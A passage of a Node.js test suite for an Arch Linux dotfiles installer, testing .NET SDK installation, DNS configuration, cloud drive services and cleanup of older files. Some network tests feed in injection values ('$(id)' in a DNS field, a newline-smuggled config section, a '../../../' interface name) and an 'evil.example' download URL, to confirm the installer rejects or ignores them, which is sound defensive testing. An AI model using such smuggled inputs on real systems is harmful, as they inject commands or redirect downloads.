    const man = path.join(home, ".dotfiles-backup/20260101-000000/manifest.tsv");
    const out = { log: r.stdout + r.stderr, read, files: Object.keys(all), mark: read(".hoangducdt-dot-sdk10"), stage: fs.readdirSync(stage),
        home: fs.readdirSync(home).filter(x => x !== ".dotfiles-backup"), plan: fs.existsSync(planf) ? fs.readFileSync(planf, "utf8") : "",
        manifest: fs.existsSync(man) ? fs.readFileSync(man, "utf8") : "" };
    fs.rmSync(d, { recursive: true, force: true });
    return out;
}
test("dev: .NET — Microsoft's SDK 10.0.4xx beside Arch's: sdk/ and sdk-manifests/ only, its runtime not newer than Arch's; root downloads and checks it", () => {
    let r = devSdk();
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.equal(r.read("sdk/10.0.405/x/y.dll"), "y");
    assert.equal(r.read("sdk-manifests/10.0.400/x"), "m");
    assert.equal(r.read("sdk/10.0.406/dotnet.dll"), null, "a runtime newer than Arch's dotnet-runtime-10.0: not picked");
    for (const f of ["shared/Microsoft.NETCore.App/10.0.16/x", "packs/Microsoft.NETCore.App.Ref/10.0.16/x", "templates/10.0.16/x", "sdk-manifests/10.0.100/x", "dotnet"])
        assert.equal(r.read(f), f === "dotnet" ? "arch-host" : "arch", f + ": Arch's, never Microsoft's");
    assert.ok(!r.files.some(f => f.startsWith("host/fxr/10.")), "host/ never written");
    assert.deepEqual(r.mark.trim().split("\n").sort(), ["sdk-manifests/10.0.400", "sdk/10.0.405"]);
    assert.match(r.manifest, /^dotnetdir\t.*\/sdk\/10\.0\.405$/m, "--restore / --uninstall take it away");
    assert.deepEqual(r.home, [], "nothing in the user's home: no download of the user's, no ~/.dotnet");
    assert.deepEqual(r.stage, [], "root's scratch folder removed");
    assert.match(r.log, /dotnet-sdk install \S+ \S+ https:\/\/\S+releases\.json linux-x64 \.hoangducdt-dot-sdk10 10\.0\.16\n/, "root is given no hash and no archive");
    assert.match(r.log, /curl .*--proto =https .*--speed-time \d+ --speed-limit \d+/);
    r = devSdk({ badHash: true });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), null);
    assert.equal(r.mark, null);
    assert.match(r.log, /!! .*10\.0\.4xx/);
    r = devSdk({ dry: true });
    assert.match(r.plan, /^file\t.*\/sdk\/10\.0\.4xx$/m);
    assert.doesNotMatch(r.log, /curl /);
    assert.doesNotMatch(devSdk({ rt: "" }).log, /curl /);
    assert.doesNotMatch(devSdk({ noSystem: true }).log, /curl /);
    r = devSdk({ releases: [{ runtime: { version: "10.0.16" }, sdk: { version: "10.0.116", files: [] } }] });
    assert.doesNotMatch(r.log, /curl-archive/);
    assert.match(r.log, /chưa có \.NET SDK 10\.0\.400/);
});
test("dev: .NET — whole already: nothing downloaded; a newer patch takes the listed one's place; a package's folder is never removed", () => {
    let r = devSdk({ old: { "sdk/10.0.405/dotnet.dll": "10.0.405" }, mark: ["sdk/10.0.405"] });
    assert.doesNotMatch(r.log, /curl-archive/);
    assert.match(r.log, /10\.0\.405 đã có/);
    r = devSdk({ old: { "sdk/10.0.404/dotnet.dll": "old", "sdk-manifests/10.0.300/x": "old" }, mark: ["sdk/10.0.404", "sdk-manifests/10.0.300"], owned: ["sdk-manifests/10.0.300"] });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.equal(r.read("sdk/10.0.404/dotnet.dll"), null, "the old patch taken away");
    assert.equal(r.read("sdk-manifests/10.0.300/x"), "old", "a folder a package owns now: kept");
    r = devSdk({ old: { "sdk/10.0.404/dotnet.dll": "mine" } });
    assert.equal(r.read("sdk/10.0.404/dotnet.dll"), "mine");
    r = devSdk({ offline: true });
    assert.match(r.log, /!! .*cần mạng/);
});
test("dev: .NET — an SDK left half-copied by a cut-off run is replaced whole, never nested", () => {
    let r = devSdk({ old: { "sdk/10.0.405.hd-new/f1.dll": "cut", "sdk-manifests/10.0.400.hd-new/x": "cut" } });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.ok(!r.files.some(f => /\.hd-new|sdk\/10\.0\.405\/10\.0\.405|f1\.dll/.test(f)), r.files.join(" "));
    r = devSdk({ old: { "sdk/10.0.405/f1.dll": "half" }, mark: ["sdk/10.0.405"] });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.equal(r.read("sdk/10.0.405/f1.dll"), null);
});
test("dev: .NET — cut off between sdk-manifests and sdk is done again; listed before it is in place (audit 12 D1#1)", () => {
    const src = fs.readFileSync(path.join(root, "modules/60-dev.sh"), "utf8");
    assert.match(src, /for leaf in "\$st"\/x\/sdk-manifests\/\* "\$st\/x\/sdk\/\$v"; do/, "the SDK itself last: once it is there, the rest is too");
    let r = devSdk({ old: { "sdk-manifests/10.0.400/x": "m" }, mark: ["sdk-manifests/10.0.400"] });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    r = devSdk({ old: { "sdk/10.0.405/dotnet.dll": "10.0.405", "sdk-manifests/10.0.400/x": "m" }, mark: ["sdk-manifests/10.0.400", "sdk/10.0.405"] });
    assert.match(r.manifest, /^dotnetdir\t.*\/sdk\/10\.0\.405$/m, "cut before the manifest line: written the next time");
    r = devSdk({ old: { "sdk/10.0.405/dotnet.dll": "mine" } });
    assert.equal(r.manifest, "", "an SDK the installer did not copy is not its to remove");
});
test("dev: .NET — what an older version copied for .NET 9 / 11 goes too, with its list (audit 12 D1#5, D2#5)", () => {
    const old = { "shared/Microsoft.NETCore.App/9.0.11/x": "ms", "sdk/9.0.300/x": "ms", "shared/Microsoft.NETCore.App/11.0.1/x": "ms", "shared/Microsoft.NETCore.App/11.0.2/x": "arch",
        ".hoangducdt-dot-sdk9": "shared/Microsoft.NETCore.App/9.0.11\nsdk/9.0.300\n", ".hoangducdt-dot-sdk11": "shared/Microsoft.NETCore.App/11.0.1\nshared/Microsoft.NETCore.App/11.0.2\n" };
    const r = devSdk({ old, call: "dotnet_legacy_off", owned: ["shared/Microsoft.NETCore.App/11.0.2"] });
    assert.ok(!r.files.some(f => /9\.0\.11|9\.0\.300|App\/11\.0\.1\/|sdk9|sdk11/.test(f)), r.files.join(" "));
    assert.equal(r.read("shared/Microsoft.NETCore.App/11.0.2/x"), "arch", "a package's folder stays");
});
test("network: a DNS value, card or gateway that is not one is refused before root writes (audit 12 D2#4)", () => {
    const ip = "exit 0", swapon = "echo /dev/zram0", base = { IFACE: "enp5s0", LAN_NAME: "Lan", DNS_PROVIDER: "custom", DNS_OVER_TLS: "no" };
    for (const bad of [{ DNS_IPV4: "not-an-ip,1.1.1" }, { DNS_IPV4: "1.1.1.1\n[main]\nx=y" }, { DNS_IPV4: "1.1.1.1#a b" }, { DNS_IPV6: "1.1.1.1" }, { DNS_IPV4: "1.1.1.1#$(id)" },
        { IFACE: "../../../tmp/ifx" }, { IFACE: ".." }, { STATIC_IPV4: "10.0.0.5/24", GATEWAY_IPV4: "x" }]) {
        const out = runMod("network", { ...base, ...bad }, { ip, swapon });
        assert.doesNotMatch(out, /ghi \/etc|sudo nmcli/, JSON.stringify(bad) + out);
    }
    const ok = runMod("network", { ...base, DNS_IPV4: "1.1.1.1#cloudflare-dns.com, 9.9.9.9", DNS_IPV6: "2606:4700:4700::1111#cloudflare-dns.com,::1" }, { ip, swapon });
    assert.match(ok, /ghi \/etc\/NetworkManager/, ok);
});
test("network: a failed resolved file is said to be systemd-resolved's (audit 12 D4#3)", () => {
    const line = fs.readFileSync(path.join(root, "modules/70-network.sh"), "utf8").split("\n").find(l => /soft_fail.*"\$RESOLVED_DNS_CONF"/.test(l));
    assert.match(line, /systemd-resolved/);
    assert.doesNotMatch(line, /NetworkManager/);
});
test("cloud drives: the short text does not say the folder must be in the home (audit 12 D4#4)", () => {
    for (const m of ["76-onedrive", "78-gdrive"]) for (const l of fs.readFileSync(path.join(root, "modules", m + ".sh"), "utf8").split("\n").filter(l => /^# desc/.test(l)))
        assert.doesNotMatch(l, /trong thư mục nhà|in your home folder:|位于主文件夹中/, l);
});
test("sell --update: a package added to a group already there is installed; one the user removed is not (audit 12 D3#2)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-sellp-"));
    try {
        const sell = path.join(d, "sell"), up = path.join(d, "up"), bin = path.join(d, "bin"), log = path.join(d, "log");
        for (const x of [path.join(up, "scripts"), bin, path.join(d, "run")]) fs.mkdirSync(x, { recursive: true });
        const g = (cwd, ...a) => spawnSync("git", ["-C", cwd, "-c", "user.name=t", "-c", "user.email=t@t", ...a], { encoding: "utf8" });
        const inst = (voice, off = "offpkg") => { fs.writeFileSync(path.join(up, "scripts/install.sh"), `case "$*" in "--list groups") printf 'voice\\t1\\td\\noff\\t1\\td\\nonedrive\\t1\\td\\n';; "--list voice") printf '${voice}';; "--list off") printf '${off}\\n';; "--list onedrive") echo odnew;; esac\n`); g(up, "add", "-A"); g(up, "commit", "-qm", voice + off); };
        fs.writeFileSync(path.join(up, "scripts/link.sh"), ":\n"); g(d, "init", "-q", "-b", "main", up); inst("whisper-cpp\\nremoved\\n"); g(d, "clone", "-q", up, sell);
        fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\nexec "$@"\n', { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "pacman"), `#!/bin/sh\n[ "$2" = whisper-cpp ] && exit 0\ngrep -qx "$2" "${d}/have" 2>/dev/null\n`, { mode: 0o755 });
        fs.mkdirSync(path.join(d, "state")); fs.writeFileSync(path.join(d, "state/sell-groups"), "voice\noff\nonedrive\n");
        const go = (rc = 0, lands = true) => { fs.writeFileSync(log, ""); const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/20-sell.sh"; quickshell_qt_hook() { :; }; pkg_install() { echo "pkg $*" >> "${log}"; ${lands ? `printf '%s\\n' "$@" >> "${d}/have"` : ":"}; }; main`],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, SELL_DIR: sell, SELL_REPO: up, SELL_REF: "", DOT_REPO: path.join(d, "nogit"), DOT_SEAL_BASE: path.join(d, "run"), DOT_STATE: path.join(d, "state"), DOT_DRY: "0", DOT_UPDATE: "1" } });
            assert.equal(r.status, rc, r.stdout + r.stderr); return fs.readFileSync(log, "utf8"); };
        inst("whisper-cpp\\nremoved\\nwtype\\n", "offpkg\\noffnew");
        const okScript = fs.readFileSync(path.join(up, "scripts/install.sh"), "utf8");
        fs.writeFileSync(path.join(up, "scripts/install.sh"), okScript + 'case "$1" in --list) ;; *) exit 1;; esac\n'); g(up, "commit", "-qam", "broken");
        assert.equal(go(1), "", "the shell's own installer failed");
        fs.writeFileSync(path.join(up, "scripts/install.sh"), okScript); g(up, "commit", "-qam", "fixed");
        assert.equal(go(0, false), "pkg wtype\n", "still new after the failed update; offline or a failed AUR build: not taken as done");
        assert.equal(go(), "pkg wtype\n", "no list kept yet: compared with the shell before this update");
        assert.equal(go(), "");
        inst("whisper-cpp\\nremoved\\nwtype\\nlater\\n");
        assert.equal(go(), "pkg later\n");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});
test("dev: .NET — DOTNET_SYSTEM / DOTNET_STAGE / DOTNET_RELEASES change nothing outside the test runner", () => {
    const env = { ...process.env, T_ROOT: root, DOTNET_SYSTEM: "/home/x", DOTNET_STAGE: "/home/x", DOTNET_RELEASES: "https://evil.example/r.json" };
    delete env.NODE_TEST_CONTEXT;
    const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/60-dev.sh"; echo "$DOTNET_SYSTEM|$DOTNET_STAGE|$DOTNET_RELEASES"`], { encoding: "utf8", env });
    assert.equal(r.stdout.trim().split("\n").pop(), "/usr/share/dotnet|/var/tmp|https://builds.dotnet.microsoft.com/dotnet/release-metadata/10.0/releases.json");
});
test("dev: .NET — runtimes / packs an older version copied are taken away before pacman; Arch's and the SDK kept", () => {
    const r = devSdk({ call: "dotnet_legacy_off", old: { "shared/Microsoft.AspNetCore.App/10.0.16/x": "ms", "templates/10.0.15/x": "ms", "sdk/10.0.405/dotnet.dll": "10.0.405", "../outside/x": "keep" },
        mark: ["shared/Microsoft.AspNetCore.App/10.0.16", "templates/10.0.15", "sdk/10.0.405", "shared/Microsoft.NETCore.App/10.0.16", "../outside"],
        owned: ["shared/Microsoft.NETCore.App/10.0.16"] });
    assert.equal(r.read("shared/Microsoft.AspNetCore.App/10.0.16/x"), null);
    assert.equal(r.read("templates/10.0.15/x"), null);
    assert.equal(r.read("shared/Microsoft.NETCore.App/10.0.16/x"), "arch", "a package's: kept");
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.equal(r.mark.trim(), "sdk/10.0.405");
    assert.doesNotMatch(devSdk({ call: "dotnet_legacy_off", mark: ["sdk/10.0.405"] }).log, /sudo bash/, "nothing old: root not asked");
});

function devDotnetOff(opts) {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-net-"));
    const bin = path.join(d, "bin"), home = path.join(d, "home");
    for (const x of [bin, home]) fs.mkdirSync(x);
    fs.mkdirSync(path.join(home, ".config/fish/conf.d"), { recursive: true }); fs.mkdirSync(path.join(home, ".config/environment.d"), { recursive: true });
    const mark = opts.ours ? "# hoangducdt-dot (module 60-dev): x\n" : "# mine\n";
    fs.writeFileSync(path.join(home, ".config/fish/conf.d/dotnet.fish"), mark);
    fs.writeFileSync(path.join(home, ".config/environment.d/60-dotnet.conf"), mark);
    fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\necho "sudo $*" >&2\ncase "$1" in test) exit 1;; esac\n', { mode: 0o755 });
    fs.writeFileSync(path.join(bin, "curl"), '#!/bin/sh\necho "curl $*" >&2\nexit 7\n', { mode: 0o755 });
    const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/60-dev.sh"; dotnet_env_off`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, DOT_DRY: opts.dry ? "1" : "0", T_ROOT: root, BACKUP: path.join(home, ".dotfiles-backup/20260101-000000") } });
    const read = f => fs.existsSync(f) ? fs.readFileSync(f, "utf8") : null;
    const out = { log: r.stdout + r.stderr, conf: read(path.join(home, ".config/fish/conf.d/dotnet.fish")), env: read(path.join(home, ".config/environment.d/60-dotnet.conf")) };
    fs.rmSync(d, { recursive: true });
    return out;
}
test("dev: the ~/.dotnet env files an older version wrote are taken away; the user's own kept", () => {
    let r = devDotnetOff({ ours: true });
    assert.doesNotMatch(r.log, /curl /);
    assert.equal(r.conf, null, "fish env taken away");
    assert.equal(r.env, null, "environment.d taken away");
    assert.match(r.log, /sudo rm -f -- \/etc\/profile\.d\/hoangducdt-dotnet\.sh/);
    r = devDotnetOff({ ours: true, dry: true });
    assert.match(r.log, /\[dry-run\] rm \S+\/conf\.d\/dotnet\.fish/);
    assert.notEqual(r.conf, null, "dry run: nothing removed");
    r = devDotnetOff({ ours: false });
    assert.equal(r.conf, "# mine\n");
    assert.equal(r.env, "# mine\n");
});

test("antigravity: puts in the app and its CLI, in the AI group, off by default", () => {
    const out = runMod("antigravity", {}, {});
    assert.match(out, /pkg_install antigravity$/m);
    assert.match(out, /pkg_install antigravity-cli$/m);
    assert.match(out, /next_step antigravity-login$/m, "its sign-in shown in the shell (audit 8 R4#M2)");
    const head = fs.readFileSync(path.join(root, "modules/83-antigravity.sh"), "utf8");
    assert.match(head, /^# group: AI$/m);
    assert.match(head, /^# default: off$/m);
});

test("fastfetch: the animated logo plays a few times, then stays still (audit 7 R5#F8)", () => {
    const shim = path.join(root, "home/.local/share/hoangducdt-dot/fetch/kitten");
    assert.ok(fs.statSync(shim).mode & 0o111, "executable");
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-kit-"));
    try {
        const real = path.join(d, "kitten");
        fs.writeFileSync(real, '#!/bin/sh\nprintf "%s\\n" "$@"\n', { mode: 0o755 });
        const run = (...a) => spawnSync(shim, a, { encoding: "utf8", env: { ...process.env, HD_KITTEN: real } }).stdout.trim().split("\n");
        assert.deepEqual(run("icat", "-n", "--stdin=no", "/x.gif"), ["icat", "--loop=3", "-n", "--stdin=no", "/x.gif"]);
        assert.deepEqual(run("@", "ls"), ["@", "ls"], "other kittens as they are");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
    const fn = fs.readFileSync(path.join(root, "home/.config/fish/functions/fastfetch.fish"), "utf8");
    assert.match(fn, /env HD_KITTEN=\(command -s kitten\) PATH=\$HOME\/\.local\/share\/hoangducdt-dot\/fetch:\(string join : \$PATH\) fastfetch --logo-type kitty-icat/);
});

test("claude / codex: their programs in the home never run on the installer's TTY", { skip: !fs.existsSync("/usr/bin/script") && "no script(1)" }, () => {
    for (const [mod, name] of [["81-claude", "claude"], ["82-codex", "codex"]]) {
        const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-tty-"));
        const home = path.join(d, "home"), lb = path.join(home, ".local/bin"), proof = path.join(d, "tty");
        fs.mkdirSync(lb, { recursive: true });
        fs.writeFileSync(path.join(lb, name), `#!/bin/sh\ntty >> "${proof}" 2>&1\necho ${name} 9.9\n`, { mode: 0o755 });
        const fakeBin = path.join(d, "bin"); fs.mkdirSync(fakeBin);
        fs.writeFileSync(path.join(fakeBin, "pacman"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
        const cmd = `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/${mod}.sh"; main`;
        spawnSync("script", ["-qec", `bash -c '${cmd}'`, "/dev/null"], { encoding: "utf8",
            env: { ...process.env, PATH: fakeBin + ":" + process.env.PATH, HOME: home, USER: "u", DOT_DRY: "1", DOT: root, T_ROOT: root, DOT_LOGS: path.join(d, "logs") } });
        const seen = fs.existsSync(proof) ? fs.readFileSync(proof, "utf8") : "";
        fs.rmSync(d, { recursive: true });
        assert.notEqual(seen, "", `${name} ran`);
        assert.doesNotMatch(seen, /\/dev\//, `${name} saw the TTY: ${seen}`);
    }
});

test("rgb: off by default; openrgb, i2c-dev loaded now and at boot, udev rules applied; shell setting untouched", () => {
    const src = fs.readFileSync(path.join(root, "modules/56-rgb.sh"), "utf8");
    assert.match(src, /^# default: off$/m);
    assert.match(src, /^# title\[en\]: /m);
    assert.match(src, /^# title\[zh\]: /m);
    const out = runMod("rgb", {}, {});
    assert.match(out, /openrgb/);
    assert.match(out, /ghi \/etc\/modules-load\.d\/hoangducdt-i2c-dev\.conf|write \/etc\/modules-load\.d\/hoangducdt-i2c-dev\.conf/);
    assert.match(out, /sudo modprobe i2c-dev/);
    assert.match(out, /sudo udevadm control --reload-rules/);
    assert.match(out, /sudo udevadm trigger/);
    assert.doesNotMatch(out, /rgb\.enabled/);
    assert.doesNotMatch(out, /REAL CALL/);
});

test("network: the DNS picked is NetworkManager's global DNS (every connection, Wi-Fi too); auto removes it", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "cloudflare", DNS_OVER_TLS: "opportunistic" }, { ip });
    assert.match(out, /ghi \/etc\/NetworkManager\/conf\.d\/zz-hoangducdt-dns\.conf/);
    assert.match(out, /\[global-dns-domain-\*\]/);
    assert.match(out, /servers=dns\+tls:\/\/1\.1\.1\.1#cloudflare-dns\.com,dns\+tls:\/\/1\.0\.0\.1#cloudflare-dns\.com,dns\+tls:\/\/\[2606:4700:4700::1111\]#cloudflare-dns\.com/);
    assert.match(out, /connection\.dns-over-tls=1/);
    assert.match(out, /sudo nmcli general reload conf/);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "custom", DNS_IPV4: "9.9.9.9", DNS_IPV6: "", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /servers=9\.9\.9\.9\n/);
    assert.match(out, /connection\.dns-over-tls=0/);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "auto", DNS_OVER_TLS: "no" }, { ip });
    assert.doesNotMatch(out, /ghi \/etc\/NetworkManager\/conf\.d/);
    assert.match(out, /sudo rm -f -- \/etc\/NetworkManager\/conf\.d\/zz-hoangducdt-dns\.conf/);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "auto", STATIC_IPV4: "10.0.0.5/24", GATEWAY_IPV4: "10.0.0.1", DNS_OVER_TLS: "no" }, { ip });
    assert.doesNotMatch(out, /global-dns/);
});

test("network: DNS lands where systemd-resolved reads it (resolved.conf.d: DNS=, DNSOverTLS=, Domains=~., no fallback); auto removes it", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "cloudflare", DNS_FALLBACK: "quad9", DNS_OVER_TLS: "opportunistic" }, { ip });
    assert.match(out, /ghi \/etc\/systemd\/resolved\.conf\.d\/zz-hoangducdt-dns\.conf/);
    assert.match(out, /^\[dry-run\] {3}DNS=1\.1\.1\.1#cloudflare-dns\.com 1\.0\.0\.1#cloudflare-dns\.com 9\.9\.9\.9#dns\.quad9\.net 149\.112\.112\.112#dns\.quad9\.net 2606:4700:4700::1111#cloudflare-dns\.com/m);
    assert.match(out, /^\[dry-run\] {3}DNSOverTLS=opportunistic$/m);
    assert.match(out, /^\[dry-run\] {3}Domains=~\.$/m);
    assert.match(out, /^\[dry-run\] {3}FallbackDNS=$/m);
    assert.match(out, /sudo systemctl try-reload-or-restart systemd-resolved\.service/);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "custom", DNS_IPV4: "9.9.9.9", DNS_IPV6: "", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /^\[dry-run\] {3}DNSOverTLS=no$/m);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "auto", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /sudo rm -f -- \/etc\/systemd\/resolved\.conf\.d\/zz-hoangducdt-dns\.conf/);
});

test("onedrive: the shell's group installed and built, its service on; the older OneDrive turned off", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-od-"));
    try {
        const sell = path.join(d, "sell"), log = path.join(d, "log"), bin = path.join(d, "bin");
        fs.mkdirSync(path.join(sell, "scripts"), { recursive: true }); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(sell, "scripts/install.sh"), `[ "$*" = "--list onedrive" ] && printf 'go\\nfuse3\\n'\n`);
        fs.writeFileSync(path.join(sell, "scripts/onedrive-build.sh"), `echo build >> "${log}"\n`);
        fs.writeFileSync(path.join(bin, "systemctl"), `#!/bin/sh\necho "systemctl $*" >> "${log}"\ncase "$*" in *is-enabled*rclone-onedrive*) exit 0;; *is-enabled*|*is-active*) exit 1;; esac\n`, { mode: 0o755 });
        const as = path.join(d, ".config/niri/cfg/autostart.local.kdl");
        fs.mkdirSync(path.dirname(as), { recursive: true });
        fs.writeFileSync(as, 'spawn-sh-at-startup "exec discord" // discord\nspawn-sh-at-startup "exec onedrivegui" // onedrivegui\n');
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/76-onedrive.sh"; untrusted() { "$@"; }; sell_seal() { SELL_SEALED="$1"; }; sell_unseal() { :; }; pkg_install() { echo "pkg $*" >> "${log}"; }; main`],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, SELL_DIR: sell, DOT_DRY: "0" } });
        assert.equal(r.status, 0, r.stdout + r.stderr);
        const calls = fs.readFileSync(log, "utf8").trim().split("\n");
        assert.ok(calls.includes("pkg go fuse3"), calls.join("\n"));
        assert.ok(calls.indexOf("build") > calls.indexOf("pkg go fuse3"));
        assert.ok(calls.includes("systemctl --user enable sell-onedrive.service"));
        assert.ok(calls.includes("systemctl --user disable --now rclone-onedrive.service"));
        assert.ok(!calls.includes("systemctl --user disable --now onedrive.service"), "not on: left alone");
        assert.equal(fs.readFileSync(as, "utf8"), 'spawn-sh-at-startup "exec discord" // discord\n');
        const dry = runMod("onedrive", {});
        assert.match(dry, /onedrive-build\.sh/);
        assert.doesNotMatch(dry, /REAL CALL/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("cloud drives: the folder picked goes to each one's settings; empty = the default; a refused one is said and not turned on", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-cloud-"));
    try {
        const sell = path.join(d, "sell"), log = path.join(d, "log"), bin = path.join(d, "bin"), warn = path.join(d, "warn");
        for (const x of [path.join(sell, "scripts"), bin, path.join(d, ".local/bin")]) fs.mkdirSync(x, { recursive: true });
        fs.writeFileSync(path.join(sell, "scripts/install.sh"), `case "$*" in "--list onedrive"|"--list gdrive") printf 'go\nfuse3\n';; esac
`);
        fs.writeFileSync(path.join(sell, "scripts/onedrive-build.sh"), `echo build >> "${log}"
`);
        fs.writeFileSync(path.join(d, ".local/bin/sell-onedrive"), `#!/bin/sh
echo "sell $*" >> "${log}"
case "$4" in *full) echo "not empty" >&2; exit 1;; esac
`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "systemctl"), `#!/bin/sh
echo "systemctl $*" >> "${log}"
case "$*" in *is-enabled*|*is-active*) exit 1;; esac
`, { mode: 0o755 });
        const go = (mod, env) => {
            fs.rmSync(log, { force: true }); fs.rmSync(warn, { force: true });
            const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/${mod}.sh"; untrusted() { "$@"; }; sell_seal() { SELL_SEALED="$1"; }; sell_unseal() { :; }; pkg_install() { :; }; main`],
                { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, SELL_DIR: sell, DOT_DRY: "0", DOT_LANG: "vi", DOT_WARNFILE: warn, ...env } });
            assert.equal(r.status, 0, r.stdout + r.stderr);
            return fs.readFileSync(log, "utf8");
        };
        for (const [mod, a, key] of [["76-onedrive", "onedrive", "ONEDRIVE_DIR"], ["78-gdrive", "gdrive", "GDRIVE_DIR"]]) {
            let c = go(mod, { [key]: d + "/My Cloud/" + a + "/" });
            assert.match(c, new RegExp(`^sell --account ${a} folder ${d}/My Cloud/${a}$`, "m"));
            assert.ok(c.indexOf("folder") < c.indexOf(`enable sell-${a}.service`), c);
            c = go(mod, {});
            assert.doesNotMatch(c, /folder/);
            assert.match(c, new RegExp(`enable sell-${a}\\.service`));
            assert.ok(fs.existsSync(path.join(d, "My Cloud", a)), "made while installing");
            fs.writeFileSync(path.join(d, "file"), "");
            c = go(mod, { [key]: path.join(d, "file/x") });
            assert.doesNotMatch(c, new RegExp(`enable sell-${a}`));
            assert.match(fs.readFileSync(warn, "utf8"), /không tạo được thư mục/);
            c = go(mod, { [key]: d + "/full" });
            assert.doesNotMatch(c, new RegExp(`enable sell-${a}`));
            assert.match(fs.readFileSync(warn, "utf8"), /không dùng được thư mục .*\/full/);
            assert.ok(!fs.existsSync(path.join(d, "full")), "left behind");
        }
        assert.match(runMod("gdrive", { GDRIVE_DIR: "/srv/g" }), /--account gdrive folder \/srv\/g;/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("onedrive / autostart: login lines dropped through a link, the last one too", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-od-"));
    try {
        const real = path.join(d, "dots/autostart.local.kdl"), as = path.join(d, ".config/niri/cfg/autostart.local.kdl");
        fs.mkdirSync(path.dirname(real), { recursive: true }); fs.mkdirSync(path.dirname(as), { recursive: true });
        fs.writeFileSync(real, 'spawn-sh-at-startup "exec onedrivegui" // onedrivegui\n');
        fs.symlinkSync(real, as);
        const bin = path.join(d, "bin"); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(bin, "systemctl"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
        const sh = (cmd) => spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/76-onedrive.sh"; ${cmd}`],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, DOT_DRY: "0", BACKUP: path.join(d, "bak") } });
        let r = sh("onedrive_old_off");
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.ok(fs.lstatSync(as).isSymbolicLink(), "the link is gone");
        assert.equal(fs.readFileSync(real, "utf8"), "");
        assert.deepEqual(fs.readdirSync(path.dirname(real)), ["autostart.local.kdl"]);
        assert.equal(fs.readFileSync(path.join(d, "bak/edit/.config/niri/cfg/autostart.local.kdl"), "utf8"), 'spawn-sh-at-startup "exec onedrivegui" // onedrivegui\n');
        r = sh('autostart_add steam "exec steam -silent"');
        assert.equal(r.status, 0, r.stdout + r.stderr);
        assert.ok(fs.lstatSync(as).isSymbolicLink(), "autostart_add: the link is gone");
        assert.match(fs.readFileSync(real, "utf8"), /exec steam -silent" \/\/ steam\n$/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("56-rgb: its description says what I2C access it gives", () => {
    const src = fs.readFileSync(path.join(root, "modules", "56-rgb.sh"), "utf8");
    assert.match(src, /^# detail: [^\n]*đọc \/ ghi được bus I2C/m);
    assert.match(src, /^# detail\[en\]: [^\n]*read \/ write the I2C/m);
    assert.match(src, /^# detail\[zh\]: [^\n]*读写 I2C/m);
    for (const [f, re] of [["README.md", /đọc \/ ghi được bus I2C/], ["README.En.md", /read \/ write the I2C/], ["README.Zh.md", /读写 I2C/]])
        assert.match(fs.readFileSync(path.join(root, f), "utf8"), re, f);
});

test("home: config.kdl includes sell-outputs.kdl before any file that may hold an output block (audit 12 D3#1)", () => {
    const text = fs.readFileSync(path.join(root, "home/.config/niri/config.kdl"), "utf8");
    const inc = [...text.matchAll(/^include "([^"]+)"/gm)].map(m => m[1]);
    assert.equal(inc[0], "sell-outputs.kdl");
    assert.equal(inc.filter(f => f === "sell-outputs.kdl").length, 1);
